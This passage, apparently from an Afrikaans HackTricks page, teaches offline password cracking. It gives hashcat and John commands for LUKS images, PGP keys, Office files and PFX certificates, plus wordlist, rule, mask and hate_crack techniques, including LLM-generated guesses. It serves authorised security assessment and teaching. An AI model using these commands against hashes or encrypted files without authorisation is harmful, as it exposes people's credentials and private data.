#### <span class="translation-source-anchor" id="method-2"></span>Metode 2

```bash
cryptsetup luksDump backup.img #Check that the payload offset is set to 4096
dd if=backup.img of=luckshash bs=512 count=4097 #Payload offset +1
hashcat -m 14600 -a 0 luckshash  wordlists/rockyou.txt
cryptsetup luksOpen backup.img mylucksopen
ls /dev/mapper/ #You should find here the image mylucksopen
mount /dev/mapper/mylucksopen /mnt
```

Nog ’n Luks-BF-tutoriaal: [http://blog.dclabs.com.br/2020/03/bruteforcing-linux-disk-encription-luks.html?m=1](http://blog.dclabs.com.br/2020/03/bruteforcing-linux-disk-encription-luks.html?m=1)

### Mysql

```bash
#John hash format
<USERNAME>:$mysqlna$<CHALLENGE>*<RESPONSE>
dbuser:$mysqlna$112233445566778899aabbccddeeff1122334455*73def07da6fba5dcc1b19c918dbd998e0d1f3f9d
```

### <span class="translation-source-anchor" id="pgpgpg-private-sleutel"></span><span class="translation-source-anchor" id="pgpgpg-private-key"></span>PGP/GPG-privaat sleutel

```bash
gpg2john private_pgp.key #This will generate the hash and save it in a file
john --wordlist=/usr/share/wordlists/rockyou.txt ./hash
```

### Cisco

<figure><img src="../images/image (663).png" alt=""><figcaption></figcaption></figure>

### <span class="translation-source-anchor" id="dpapi-master-key"></span>DPAPI-hoofsleutel

Gebruik [https://github.com/openwall/john/blob/bleeding-jumbo/run/DPAPImk2john.py](https://github.com/openwall/john/blob/bleeding-jumbo/run/DPAPImk2john.py) en daarna john

### <span class="translation-source-anchor" id="open-office-wagwoordbeskermde-kolom"></span><span class="translation-source-anchor" id="open-office-pwd-protected-column"></span>Open Office-kolom wat met ’n wagwoord beskerm is

As jy ’n xlsx-lêer het met ’n kolom wat deur ’n wagwoord beskerm word, kan jy die beskerming verwyder:

- **Laai dit op na Google Drive** en die wagwoord sal outomaties verwyder word
- Om die beskerming **te verwyder**, doen dit **met die hand**:

```bash
unzip file.xlsx
grep -R "sheetProtection" ./*
# Find something like: <sheetProtection algorithmName="SHA-512"
hashValue="hFq32ZstMEekuneGzHEfxeBZh3hnmO9nvv8qVHV8Ux+t+39/22E3pfr8aSuXISfrRV9UVfNEzidgv+Uvf8C5Tg" saltValue="U9oZfaVCkz5jWdhs9AA8nA" spinCount="100000" sheet="1" objects="1" scenarios="1"/>
# Remove that line and rezip the file
zip -r file.xls .
```

### <span class="translation-source-anchor" id="pfx-certificates"></span>PFX-sertifikate

```bash
# From https://github.com/Ridter/p12tool
./p12tool crack -c staff.pfx -f /usr/share/wordlists/rockyou.txt
# From https://github.com/crackpkcs12/crackpkcs12
crackpkcs12 -d /usr/share/wordlists/rockyou.txt ./cert.pfx
```

## <span class="translation-source-anchor" id="gereedskap"></span><span class="translation-source-anchor" id="tools"></span>Hulpmiddels

**Voorbeelde van hashes:** [https://openwall.info/wiki/john/sample-hashes](https://openwall.info/wiki/john/sample-hashes)

### Hash-identifier

```bash
hash-identifier
> <HASH>
```

### <span class="translation-source-anchor" id="woordelyste"></span><span class="translation-source-anchor" id="wordlists-1"></span>Woordlyste

- **Rockyou**
- [**Probable-Wordlists**](https://github.com/berzerk0/Probable-Wordlists)
- [**Kaonashi**](https://github.com/kaonashi-passwords/Kaonashi/tree/master/wordlists)
- [**Seclists - Wagwoorde**](https://github.com/danielmiessler/SecLists/tree/master/Passwords)

### <span class="translation-source-anchor" id="woordelys-genereringsnutsgoed"></span><span class="translation-source-anchor" id="wordlist-generation-tools"></span>**Hulpmiddels vir die generering van woordlyste**

- [**kwprocessor**](https://github.com/hashcat/kwprocessor)**:** Gevorderde sleutelbordloopgenerator met konfigureerbare basiskarakters, sleutelkaart en roetes.

```bash
kwp64.exe basechars\custom.base keymaps\uk.keymap routes\2-to-10-max-3-direction-changes.route -o D:\Tools\keywalk.txt
```

### <span class="translation-source-anchor" id="john-mutation"></span>John-mutasie

Lees _**/etc/john/john.conf**_ en stel dit op.

```bash
john --wordlist=words.txt --rules --stdout > w_mutated.txt
john --wordlist=words.txt --rules=all --stdout > w_mutated.txt #Apply all rules
```

### Hashcat

#### <span class="translation-source-anchor" id="hashcat-attacks"></span>Hashcat-aanvalle

- **Woordlysaanval** (`-a 0`) met reëls

**Hashcat** kom reeds met ’n **gids wat reëls bevat**, maar jy kan [**ander interessante reëls hier**](https://github.com/kaonashi-passwords/Kaonashi/tree/master/rules) vind.

```
hashcat.exe -a 0 -m 1000 C:\Temp\ntlm.txt .\rockyou.txt -r rules\best64.rule
```

#### <span class="translation-source-anchor" id="verduidelik-en-profileer-rule-files"></span><span class="translation-source-anchor" id="explain-and-profile-rule-files"></span>Verduidelik en profileer reëllêers

Hashcat-reëls voer opkodes van links na regs uit. Dit is maklik om verkeerd te lees wanneer bewerkings by posisie nul plaasvind: `^e ^h ^t` voeg eers `e`, dan `h` en dan `t` vooraan by, en verander dus `password` na `thepassword`. Vervangings is hooflettergevoelige greepvergelykings, so ’n reël soos `sa@` het geen uitwerking op ’n hoofletter-`A` nie. Toets onbekende reëls teen verteenwoordigende basiswoorde in kleinletters, hoofletters en ’n mengsel van die twee voordat jy GPU-tyd daaraan bestee.<sup>[[6]](#references)[[9]](#references)</sup>

[HashcatRosetta](https://github.com/bandrel/HashcatRosetta) kan elke tussenliggende kandidaat wys en die verspreiding van opkodes in ’n volledige reëllêer opsom. Statiese opkodetellings wys of ’n lêer meestal karakters agteraan byvoeg, vooraan byvoeg, vervang of afsny. Dit bewys nie dat ’n reël ’n wagwoord sal kraak nie, maar dit help om ’n reëlstel te kies wat ooreenstem met die waargenome wagwoordpatrone van die teikenpopulasie.<sup>[[6]](#references)[[9]](#references)</sup>

```bash
uv tool install git+https://github.com/bandrel/HashcatRosetta.git
hashcat-rosetta --explain '^e ^h ^t' --baseword password
hashcat-rosetta rules.rule --analyze-rules
```

#### <span class="translation-source-anchor" id="verminder-oorbodige-reëls-met-debug-logboeke"></span><span class="translation-source-anchor" id="reduce-redundant-rules-with-debug-logs"></span>Verminder oortollige reëls met ontfoutloglêers

Hashcat se ontfoutmodus teken reëltransformasies afsonderlik van normale status- en resultaatuitvoer aan. Modus `4` skryf `baseword:rule:candidate`; modus `5` voeg die bronwoordlys by. Stel altyd `--debug-file` uitdruklik in. Anders maak Hashcat `hashcat.debugfile` in sy profielgids oop, en om stdout te herlei, vang die konsole-uitvoer vas eerder as hierdie rekords. Ontfoutlêers word in aanhegmodus oopgemaak; verwyder of roteer dus ’n ou lêer voor ’n nuwe meting en beskerm dit, want dit bevat basiswoorde en kandidate in gewone teks.<sup>[[7]](#references)[[8]](#references)[[9]](#references)</sup>

```bash
rm -f debug.txt
hashcat -m 1000 -a 0 --debug-mode 5 --debug-file debug.txt \
  -r rules.rule hashes.txt wordlist.txt
hashcat-rosetta debug.txt --rules --metric candidates --top 25
hashcat-rosetta debug.txt --basewords --detail
hashcat-rosetta debug.txt --wordlists --detail
hashcat-rosetta debug.txt --export report.json --format json
```

Gebruik `frequency` om die reëls te vind wat die meeste toegepas word, `basewords` om die dekking van afsonderlike invoere te meet, en `candidates` om afsonderlike uitsette te tel. Rangskikking van kandidate is gewoonlik die beste beginpunt om reëls uit te dun, want ’n reël wat gereeld toegepas word, kan steeds baie invoere tot duplikaatkandidate laat saamval. Kopieer die reëls met die hoogste waarde na ’n kleiner lêer, voer dit weer teen die oorblywende hashes uit en vergelyk die verslae tussen lopies. Modus `5` wys ook of elke bronwoordlys bruikbare basiswoorde bydra; dwing ontleding af met `--debug-mode 4` of `--debug-mode 5` wanneer dubbelpunte in die data outomatiese opsporing dubbelsinnig maak.<sup>[[6]](#references)[[9]](#references)</sup>

- **Woordlys-kombineerder**-aanval

Dit is moontlik om **2 woordlyste in 1 te kombineer** met hashcat.\
As lys 1 die woord **"hello"** bevat en die tweede lys 2 reëls met die woorde **"world"** en **"earth"** bevat, sal die woorde `helloworld` en `helloearth` gegenereer word.

```bash
# This will combine 2 wordlists
hashcat.exe -a 1 -m 1000 C:\Temp\ntlm.txt .\wordlist1.txt .\wordlist2.txt

# Same attack as before but adding chars in the newly generated words
# In the previous example this will generate:
## hello-world!
## hello-earth!
hashcat.exe -a 1 -m 1000 C:\Temp\ntlm.txt .\wordlist1.txt .\wordlist2.txt -j $- -k $!
```

#### <span class="translation-source-anchor" id="grammatika-gedrewe-combinator-attacks-geënkripteerde-office-voorbeeld"></span><span class="translation-source-anchor" id="grammar-driven-combinator-attacks-encrypted-office-example"></span>Grammatika-gedrewe kombinatoriese aanvalle (voorbeeld van ’n geënkripteerde Office-dokument)

’n Wagwoord kan lank wees en verskeie karakterklasse bevat, maar steeds ’n klein **effektiewe soekruimte** hê wanneer dit ’n bekende grammatika volg. Vir ’n geënkripteerde Office-dokument wat tydens ’n gemagtigde assessering verkry is, onttrek `office2john.py` die wagwoordverifikasierekord; dit maak plaaslike wagwoordraaiskote moontlik sonder aanlyn rekeninguitsluitings, beperking van versoektempo of MFA. Dit omseil nie die dokumentenkripsie nie.<sup>[[2]](#references)[[5]](#references)</sup>

Verwyder die lêernaamveld wat John vooraan byvoeg sodat Hashcat slegs die verifikasierekord ontvang:<sup>[[2]](#references)</sup>

```bash
python3 /path/to/office2john.py secrets.xlsx | sed 's/^[^:]*://' > office.hash
head -c 40 office.hash; echo
```

Kies `-m` op grond van die onttrekte voorvoegsel eerder as die lêeruitbreiding. Hashcat koppel `$office$*2007*`, `$office$*2010*` en `$office$*2013*` onderskeidelik aan modusse `9400`, `9500` en `9600`; ouer `$oldoffice$0/$1`- en `$oldoffice$3/$4`-rekords gebruik onderskeidelik modusse `9700` en `9800`.<sup>[[3]](#references)</sup>

As inligting uit wagwoordhergebruik, beleide, wenke of mense wat die gebruiker ken ’n patroon soos `<word><number><optional !><word>` openbaar, genereer die voorvoegsel wat onafhanklik opgesom kan word as die linkerwoordelys. Hierdie voorbeeld toets getalle van `0` tot `99`; vervang die reeks en transformasies met dié wat deur die assessering se bevindings ondersteun word.<sup>[[5]](#references)</sup>

```bash
while IFS= read -r word; do
  for number in $(seq 0 99); do
    printf '%s%s\n%s%s!\n' "$word" "$number" "$word" "$number"
  done
done < words.txt > wordsAndNumbers.txt
```

Hashcat se aanvalmodus `1` voeg elke reël van die regterwoordeboek agter elke reël van die linkerwoordeboek, sodat lêers met `L` en `R` reëls `L × R` kandidate oplewer voordat enige transformasiereëls toegepas word. Die volgende opdrag is spesifiek vir ’n ou `$oldoffice$3/$4`-rekord; verander die modus vir ander Office-formate.<sup>[[3]](#references)[[4]](#references)[[5]](#references)</sup>

```bash
hashcat -m 9800 -a 1 office.hash wordsAndNumbers.txt english-88k-upper.txt
```

Hierdie voorafverwerkingspatroon geld ook vir ander formate wat vanlyn geverifieer kan word: lys slegs aanneemlike hooflettergebruik, datums, skeidingstekens, syfers of leestekens vir een komponent op, en kombineer dit dan met die oorblywende komponent in plaas daarvan om die nominale volle lengte met brute force te probeer.<sup>[[4]](#references)[[5]](#references)</sup>

- **Maskeraanval** (`-a 3`)

```bash
# Mask attack with simple mask
hashcat.exe -a 3 -m 1000 C:\Temp\ntlm.txt ?u?l?l?l?l?l?l?l?d

hashcat --help #will show the charsets and are as follows
? | Charset
===+=========
l | abcdefghijklmnopqrstuvwxyz
u | ABCDEFGHIJKLMNOPQRSTUVWXYZ
d | 0123456789
h | 0123456789abcdef
H | 0123456789ABCDEF
s | !"#$%&'()*+,-./:;<=>?@[\]^_`{|}~
a | ?l?u?d?s
b | 0x00 - 0xff

# Mask attack declaring custom charset
hashcat.exe -a 3 -m 1000 C:\Temp\ntlm.txt -1 ?d?s ?u?l?l?l?l?l?l?l?1
## -1 ?d?s defines a custom charset (digits and specials).
## ?u?l?l?l?l?l?l?l?1 is the mask, where "?1" is the custom charset.

# Mask attack with variable password length
## Create a file called masks.hcmask with this content:
?d?s,?u?l?l?l?l?1
?d?s,?u?l?l?l?l?l?1
?d?s,?u?l?l?l?l?l?l?1
?d?s,?u?l?l?l?l?l?l?l?1
?d?s,?u?l?l?l?l?l?l?l?l?1
## Use it to crack the password
hashcat.exe -a 3 -m 1000 C:\Temp\ntlm.txt .\masks.hcmask
```

#### <span class="translation-source-anchor" id="valideer-hcmask-lêers-voor-n-uitvoering"></span><span class="translation-source-anchor" id="validate-hcmask-files-before-a-run"></span>Valideer `.hcmask`-lêers voor ’n aanval

’n Verkeerd geformateerde reël kan tussen geldige maskers verlore raak. Valideer dus die volledige lêer en die geraamde sleutelruimte daarvan voordat jy die aanval begin. HashcatRosetta meld die reël wat die fout veroorsaak en gee ’n nie-nul-uitgangstatus terug wanneer enige masker ongeldig is. Dit maak die kontrole geskik vir skripte of CI.<sup>[[6]](#references)[[9]](#references)</sup>

```bash
hashcat-rosetta masks.hcmask --verify-masks
```

Moenie maskerlêers met generiese CSV- of teksontleders normaliseer nie. Hashcat ondersteun pasgemaakte karakterstelle `?1` tot `?8`, behandel `#` slegs as ’n kommentaar wanneer dit die eerste greep is, en verwyder terugskuinsstreep-ontsnappings in een deurloop voordat dit `?`-tokens interpreteer. Daarom is voorafgaande witspasie voor `#` maskerdata, en ontsnapping kan verander of ’n reeks ’n letterlike waarde of ’n karakterstel-token is.<sup>[[6]](#references)[[9]](#references)</sup>

- Woordlys + Masker (`-a 6`) / Masker + Woordlys (`-a 7`)-aanval

```bash
# Mask numbers will be appended to each word in the wordlist
hashcat.exe -a 6 -m 1000 C:\Temp\ntlm.txt \wordlist.txt ?d?d?d?d

# Mask numbers will be prepended to each word in the wordlist
hashcat.exe -a 7 -m 1000 C:\Temp\ntlm.txt ?d?d?d?d \wordlist.txt
```

#### <span class="translation-source-anchor" id="hashcat-passe-wat-op-die-teiken-afgestem-is-met-hate_crack"></span><span class="translation-source-anchor" id="target-trained-hashcat-passes-with-hate_crack"></span>Teikengerigte Hashcat-passe met hate_crack

[hate_crack](https://github.com/trustedsec/hate_crack) orkestreer plaaslike Hashcat-passe nadat jy ’n hash-lêer het en die Hashcat-modus daarvan ken. Hashcat self moet afsonderlik geïnstalleer word. Kloon met submodules, voer `make` uit en begin dan ’n interaktiewe sessie; die voorbeeldmodus `1000` is NTLM, nie ’n universele verstek nie. Vir bestaande klone moet `git submodule update --init --recursive` uitgevoer word voordat die PCFG- en PRINCE-LING-opsies gebruik word.<sup>[[13]](#references)[[14]](#references)</sup>

```bash
git clone --recurse-submodules https://github.com/trustedsec/hate_crack.git
cd hate_crack
make
hate_crack hashes.txt 1000
```

**Leer ’n grammatika uit herwonne klaartekste.** Voer eers ’n woordeboek- en reëlronde uit en lei dan `pcfg_cracker` op met klaartekste wat vir die teiken relevant is. Stel `pcfgRuleset` in `config.json` op die opgeleide reëlstel en kies PCFG (kieslys `20`) om waarskynlike strukture na Hashcat te stroom, of PRINCE-LING (`21`) om ’n grammatika-geleide PRINCE-basislys saam te stel. Beperk die twee opwekkers met `pcfgMaxCandidates` en `pcfgPrinceLingMaxCandidates`; hate_crack lei nie die grammatika vir jou op nie. PCFG leer die waarskynlikheid van strukture soos ’n basiswoord gevolg deur syfers en simbole, anders as die vaste grammatika in die [kombinatorvoorbeeld](#grammar-driven-combinator-attacks-encrypted-office-example).<sup>[[10]](#references)[[13]](#references)[[14]](#references)</sup>

```bash
cd pcfg_cracker
python3 trainer.py -t ../target-plaintexts.txt -r TARGET
cd ..
# Set pcfgRuleset to TARGET in config.json, then select 20 or 21.
hate_crack hashes.txt 1000
```

**Lei reëls agteruit af uit bekende wagwoorde.** Spoonman (kieslys `22`) neem ’n korpus gewone teks, insluitend die huidige sessie se nieleë `.out`-lêer, en lei basiswoorde met kleinletters en Hashcat-reëls af wat die waargenome wagwoorde rekonstrueer. Dit rangskik reëls volgens die aantal wagwoorde in die korpus wat hulle kan herskep. Begin met die vlak wat die boonste 50% dek en brei dit slegs uit as die bykomende sleutelruimte geregverdig is; kombineer afgeleide basiswoorde met ander relevante woordlyste wanneer die ontbrekende stam, eerder as die wysiging, die dekking beperk. Hashcat aanvaar hoogstens 31 funksies per reël, en sy posisie-alfabet kan slegs indekse `0`–`35` aanspreek; Spoonman gebruik ’n letterlike basiswoord en ’n reël wat niks doen wanneer ’n wagwoord nie geënkodeer kan word nie. Baie groot korpusse kan die maksimum van sy teller met begrensde geheue bereik; lees dus die gerapporteerde dekking eerder as om volle rekonstruksie te aanvaar. Sien [Hashcat-reëlgedrag](#explain-and-profile-rule-files) voordat jy die uitvoer onafhanklik hergebruik.<sup>[[12]](#references)[[13]](#references)[[14]](#references)</sup>

**Kies ’n generator volgens die beskikbare bewyse.** OMEN (`13`) lei ’n karakteroorgangsmodel uit ’n wagwoordlys af en genereer kandidate in waarskynlikheidsvolgorde, begrens deur `omenMaxCandidates`. Markov-brutekrag (`15`) kan eerder ’n `.hcstat2`-tabel uit die huidige `.out`-gekraakte wagwoorde of ’n gekose lys bou en ’n inkrementele lengtereeks toets. Wanneer die inligting oor die teiken prosa eerder as wagwoorde is, voer N-gram (`16`) ’n korpus, insluitend gzip-invoer, aan `ngramX.bin`; sy verstekgroepgrootte is drie. Dit is alternatiewe, nie drie kopieë van dieselfde kandidaatlys nie.<sup>[[11]](#references)[[13]](#references)[[14]](#references)</sup>

**Brei slegs klein, geloofwaardige poele uit.** Permutation (`17`) herrangskik elke karakter in elke invoerwoord, sodat selfs een woord van agt karakters `8!` rangskikkings oplewer. Combipow (`19`) genereer nieleë subversamelingkombinasies uit ’n kort poel wagfrasewoorde; `-s` voeg spasies in, en die hulpmiddel verwerp meer as 63 invoerreëls. Combinator (`6`) kan verskeie woordlyste met skeidingstekens via `--sepFill` saamvoeg; gewone aaneenskakeling van twee lyste word deur die [ingeboude Hashcat-kombineerder](#hashcat-attacks) hierbo gedek.<sup>[[13]](#references)[[14]](#references)</sup>

**Beplan hulpbronne vir terugvoer-gebaseerde aanvalle.** Fingerprint (`5`) brei pas gekraakte wagwoorde iteratief uit met toenemende fragmentlengtes, eerder as om die hele korpus elke ronde weer uit te brei; sy drempel vir die sleutelruimte van kombinasies slaan ’n buitensporig groot `-a 1`-deurloop oor. Hybrid (`7`) probeer goedkoper `?s?d`-toevoegings voordat dit breër `?a`-maskers vooraan en agteraan byvoeg, met `hcatHybridMaxRuntime` wat die looptyd begrens. Dit is belangrik omdat die koste van ’n hibriede deurloop die woordlysgrootte vermenigvuldig met die maskerruimte is; ’n breë masker teen ’n groot lys kan dus die aanvanklike deurlope verreweg oortref.<sup>[[13]](#references)[[14]](#references)</sup>

**Genereer kandidate uit herwonne wagwoorde met ’n plaaslike LLM.** Nadat ’n aanvanklike deurloop ’n nieleë `<hashfile>.out` opgelewer het, kan hate_crack se LLM-aanval (hoofkieslys `12`, subkieslys **Gekraakte wagwoorde** `3`) teikenspesifieke basiswoorde, jare, agtervoegsels en hooflettergebruik aflei en dan nuwe kandidate aan Hashcat voorlê. Klein korpusse kan herwonne wagwoorde in gewone teks in die modelaanporring insluit; groter korpusse word eerder as statistiek opgesom. Dit veralgemeen waargenome konvensies eerder as om bloot die vaste [reëls](#explain-and-profile-rule-files) of [maskers](#hashcat-attacks) hierbo te herhaal.<sup>[[13]](#references)[[14]](#references)</sup>

Stel ’n reeds beskikbare plaaslike Ollama-model in hate_crack se `.env` op; dit laai nie die model outomaties af nie. `OLLAMA_NO_CLOUD=true` verwerp modelle met ’n cloud-merker en eindpuntadresse buite die plaaslike netwerk. ’n Localhost-eindpunt alleen is onvoldoende: Ollama kan ’n `-cloud`-model op afstand deur ’n instaanbediener bereik, en aanporrings kan herwonne wagwoorde in gewone teks of korpusstatistiek bevat. Hierdie instelling laat steeds eindpunte op private netwerke toe en kan nie ’n vervoerinstaanbediener uitsluit nie; verifieer dus die inferensiepad voordat jy kliëntdata stuur.<sup>[[13]](#references)[[14]](#references)[[15]](#references)</sup>

```dotenv
LLM_BACKEND=ollama
OLLAMA_HOST=localhost:11434
OLLAMA_MODEL=qwen3:4b-instruct
OLLAMA_NO_CLOUD=true
```

```bash
hate_crack hashes.txt 1000
# Select 12 (LLM Attack), then 3 (Cracked passwords).
```

Vergelyk die kandidaatopbrengs met dié van goedkoper deurlope met reëls, maskers en teikenspesifieke opleiding voordat jy ’n groter begroting toeken. Die model genereer raaiskote; Hashcat toets hulle steeds teen die hashes.<sup>[[13]](#references)[[14]](#references)</sup>

#### <span class="translation-source-anchor" id="hashcat-modes"></span>Hashcat-modusse

```bash
hashcat --example-hashes | grep -B1 -A2 "NTLM"
```

Linux-hashes kraak - /etc/shadow-lêer

```
 500 | md5crypt $1$, MD5(Unix)                          | Operating-Systems
3200 | bcrypt $2*$, Blowfish(Unix)                      | Operating-Systems
7400 | sha256crypt $5$, SHA256(Unix)                    | Operating-Systems
1800 | sha512crypt $6$, SHA512(Unix)                    | Operating-Systems
```

Kraak van Windows-hashes

```
3000 | LM                                               | Operating-Systems
1000 | NTLM                                             | Operating-Systems
```

Kraking van algemene toepassingshashes

```
  900 | MD4                                              | Raw Hash
    0 | MD5                                              | Raw Hash
 5100 | Half MD5                                         | Raw Hash
  100 | SHA1                                             | Raw Hash
10800 | SHA-384                                          | Raw Hash
 1400 | SHA-256                                          | Raw Hash
 1700 | SHA-512                                          | Raw Hash
```



## <span class="translation-source-anchor" id="references"></span>Verwysings

- [1] [Binne GoBruteforcer: KI-gegenereerde bedienerverstekwaardes, swak wagwoorde en kripto-gefokusde veldtogte](https://research.checkpoint.com/2026/inside-gobruteforcer-ai-generated-server-defaults-weak-passwords-and-crypto-focused-campaigns/)
- [2] [John the Ripper: `office2john.py`](https://github.com/openwall/john/blob/bleeding-jumbo/run/office2john.py)
- [3] [Hashcat-voorbeeldhashes en Microsoft Office-modusse](https://hashcat.net/wiki/doku.php?id=example_hashes)
- [4] [Hashcat se kombinasie-aanval](https://hashcat.net/wiki/doku.php?id=combinator_attack)
- [5] [Boedelbeplanning van aanmeldbewyse](https://pentestpartners.com/security-blog/estate-planning-of-credentials)
- [6] [HashcatRosetta-bewaarplek](https://github.com/bandrel/HashcatRosetta)
- [7] [Hashcat se debug-file-implementering](https://github.com/hashcat/hashcat/blob/master/src/debugfile.c)
- [8] [Hashcat se opdragreëlhulp](https://github.com/hashcat/hashcat/blob/master/docs/hashcat-help.md)
- [9] [HashcatRosetta: Lees die Rosetta-steen van wagwoordkraking](https://trustedsec.com/blog/hashcatrosetta-reading-the-rosetta-stone-of-password-cracking)
- [10] [PCFG Cracker-bewaarplek en gebruik](https://github.com/lakiw/pcfg_cracker)
- [11] [OMEN-bewaarplek en gebruikersgids](https://github.com/RUB-SysSec/OMEN)
- [12] [Spoonman se oorspronklike kwessie en ontwerp vir reël-afleiding](https://github.com/trustedsec/hate_crack/issues/169)
- [13] [hate_crack-bewaarplek en aanvalsdokumentasie](https://github.com/trustedsec/hate_crack)
- [14] [Wat is nuut in hate_crack sedert 2.0](https://trustedsec.com/blog/whats-new-in-hate-crack-since-2-0)
- [15] [hate_crack se LLM-bestemmingsbeleid](https://github.com/trustedsec/hate_crack/blob/main/hate_crack/llm.py)
- [16] [bkcrack-gebruik](https://github.com/kimci86/bkcrack/blob/master/readme.md)
- [17] [bkcrack se tutoriaal oor bekende gewone teks](https://github.com/kimci86/bkcrack/blob/master/example/tutorial.md)
{{#include ../banners/hacktricks-training.md}}
